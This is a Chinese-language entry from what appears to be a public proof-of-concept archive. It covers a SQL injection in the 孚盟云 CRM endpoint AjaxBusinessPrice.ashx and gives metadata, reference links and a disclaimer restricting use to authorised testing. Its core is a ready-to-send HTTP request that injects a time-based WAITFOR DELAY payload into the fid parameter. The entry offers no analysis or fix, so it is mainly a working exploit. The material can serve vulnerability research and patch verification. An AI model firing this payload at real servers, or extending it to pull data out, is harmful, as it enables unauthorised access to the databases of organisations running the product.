---
title: 孚盟云 AjaxBusinessPrice.ashx SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 孚盟云
product: 孚盟云
published: '2025-10-11'
poc: Public
language: http
source: https://vip.vulbox.com/detail/1976836062311485440
biupoc_url: https://poc.biu.life/ti/azW7zHbB8_yBAds1VaOTO86oauY2D_h2rBC2qsgfLOXSO81LqxvvF1PEfh7NOJWHYcdZKIkgmr5UXrV3yJUDr7DJ3GRLF9OJ7hSG
references:
- https://mrxn.net/jswz/fumacrm-Dingding-Ajax-AjaxBusinessPrice-sqli.html
- https://security.zone.ci/secarticles/wx/488030.html
- https://cn-sec.com/archives/4587811.html
- https://www.gm7.org/archives/32369
- https://mrxn.net/tag/sql%E6%B3%A8%E5%85%A5/page/3
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E5%AD%9A%E7%9B%9F%E4%BA%91-AjaxMethod.ashx-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_41904294/article/details/135708887
- https://cn-sec.com/archives/4562176.html
---

# 孚盟云 AjaxBusinessPrice.ashx SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/azW7zHbB8_yBAds1VaOTO86oauY2D_h2rBC2qsgfLOXSO81LqxvvF1PEfh7NOJWHYcdZKIkgmr5UXrV3yJUDr7DJ3GRLF9OJ7hSG) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：孚盟云
- **收录日期**：2025-10-11
- **PoC 状态**：Public

## 描述

孚盟云 AjaxBusinessPrice.ashx SQL注入漏洞

## PoC

```http
GET /m/Dingding/Ajax/AjaxBusinessPrice.ashx?action=GetBmailByFid&fid=-1';WAITFOR+DELAY+'0:0:8'-- HTTP/1.1
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9,en;q=0.8
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36
```

独立文件：[`pocs/2025/2025_孚盟云-ajaxbusinessprice-ashx-sql注入漏洞.http`](../../pocs/2025/2025_孚盟云-ajaxbusinessprice-ashx-sql注入漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/1976836062311485440
- https://mrxn.net/jswz/fumacrm-Dingding-Ajax-AjaxBusinessPrice-sqli.html
- https://security.zone.ci/secarticles/wx/488030.html
- https://cn-sec.com/archives/4587811.html
- https://www.gm7.org/archives/32369
- https://mrxn.net/tag/sql%E6%B3%A8%E5%85%A5/page/3
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E5%AD%9A%E7%9B%9F%E4%BA%91-AjaxMethod.ashx-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_41904294/article/details/135708887
- https://cn-sec.com/archives/4562176.html
